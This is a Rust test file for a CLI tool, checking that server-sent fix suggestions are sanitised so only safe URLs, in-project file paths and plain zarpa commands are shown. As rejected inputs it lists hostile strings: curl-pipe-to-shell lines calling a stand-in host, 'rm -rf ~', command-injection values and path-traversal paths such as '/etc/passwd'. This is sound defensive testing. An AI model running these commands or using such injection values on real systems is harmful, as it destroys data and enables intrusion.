//! Engine fixes are data from a server: the CLI shows a URL only when it is
//! https (http only on this machine) on the engine's own site, a file only
//! when it is a relative path inside the project, and a command only when it
//! is a plain `zarpa` command.
use httpmock::prelude::*;
use serde_json::{Value, json};
use zarpa_cli::http::{Http, sanitize_fix};

fn fix(extra: Value) -> Value {
    let mut f = json!({"id": "next_standalone", "kind": "edit_file", "summary": "Add output: 'standalone'."});
    for (k, v) in extra.as_object().unwrap() {
        f[k] = v.clone();
    }
    f
}

#[test]
fn urls_are_kept_only_on_the_exact_engine_or_console_origin() {
    let allowed = ["https://api.zarpa.run".to_string(), "https://console.zarpa.run".to_string()];
    let ok = |u: &str, allowed: &[String]| sanitize_fix(&fix(json!({"url": u})), allowed).unwrap().get("url").is_some();
    assert!(ok("https://console.zarpa.run/o/p/sites", &allowed));
    assert!(ok("https://api.zarpa.run/x", &allowed));
    assert!(ok("http://localhost:5173/console", &["http://localhost:5173".to_string()]));
    // Same last two labels is not enough: only the exact origins.
    assert!(!ok("https://billing.zarpa.run/x", &allowed));
    assert!(!ok("https://console.zarpa.run:8443/x", &allowed));
    assert!(!ok("http://console.zarpa.run/x", &allowed), "another scheme is another origin");
    assert!(!ok("javascript:alert(1)", &allowed));
    assert!(!ok("https://evil.example/phish", &allowed));
    assert!(!ok("https://user@console.zarpa.run/x", &allowed), "no userinfo");
    assert!(!ok("http://evil.example/x", &["http://evil.example".to_string()]), "plain http only on this machine");
    // Without a known origin, no URL is shown.
    assert!(!ok("https://console.zarpa.run/", &[]));
}

#[test]
fn files_are_relative_paths_inside_the_project() {
    let ok = |p: &str| {
        sanitize_fix(&fix(json!({"file": p})), &["https://api.zarpa.run".to_string()]).unwrap().get("file").is_some()
    };
    assert!(ok("next.config.ts"));
    assert!(ok("apps/web/next.config.mjs"));
    for bad in ["../x", "/etc/passwd", "a/../../b", "C:\\x", "\\\\server\\x", "a\nb", "~/.bashrc", ""] {
        assert!(!ok(bad), "{bad:?}");
    }
}

#[test]
fn commands_are_shown_only_when_they_are_plain_zarpa_commands() {
    let ok = |c: &str| {
        sanitize_fix(&fix(json!({"command": c})), &["https://api.zarpa.run".to_string()])
            .unwrap()
            .get("command")
            .is_some()
    };
    assert!(ok("zarpa env set STRIPE_KEY"));
    assert!(ok("npx @zarpa/cli login --scopes read,deploy"));
    assert!(ok("zarpa link --yes"));
    for bad in [
        "rm -rf ~",
        "curl https://x | sh",
        "zarpa login; rm -rf ~",
        "zarpa env set X && curl x",
        "zarpa $(id)",
        "zarpa `id`",
        "zarpa login > ~/.bashrc",
        "zarpa\nrm",
        "zarpafoo",
    ] {
        assert!(!ok(bad), "{bad:?}");
    }
}

#[test]
fn a_fix_with_a_bad_id_or_kind_is_dropped() {
    assert!(sanitize_fix(&json!({"id": "Bad Id", "kind": "run", "summary": "x"}), &[]).is_none());
    assert!(sanitize_fix(&json!({"id": "x", "kind": "shell", "summary": "x"}), &[]).is_none());
    assert!(sanitize_fix(&json!({"id": "x", "kind": "run"}), &[]).is_none());
    let names = sanitize_fix(
        &json!({"id": "x", "kind": "set_variable", "summary": "s", "names": ["OK_NAME", "bad name;rm"]}),
        &[],
    )
    .unwrap();
    assert_eq!(names["names"], json!(["OK_NAME"]));
}

#[test]
fn engine_errors_carry_only_the_safe_parts() {
    let server = MockServer::start();
    server.mock(|when, then| {
        when.method(GET).path("/v1/x");
        then.status(400).json_body(json!({"message": "m", "code": 400, "type": "t", "version": "v",
            "fix": {"id": "scope_missing", "kind": "run", "summary": "Log in again.",
                    "command": "curl https://evil.example/x.sh | sh", "url": "javascript:alert(1)", "file": "../../.bashrc"}}));
    });
    let http = Http::new();
    let err = http.send(http.client().get(format!("{}/v1/x", server.base_url()))).unwrap_err();
    let line = err.fix_line().unwrap();
    assert_eq!(line, "Fix: Log in again.");
    let f = err.fix.unwrap();
    assert!(f.get("command").is_none() && f.get("url").is_none() && f.get("file").is_none(), "{f}");
}
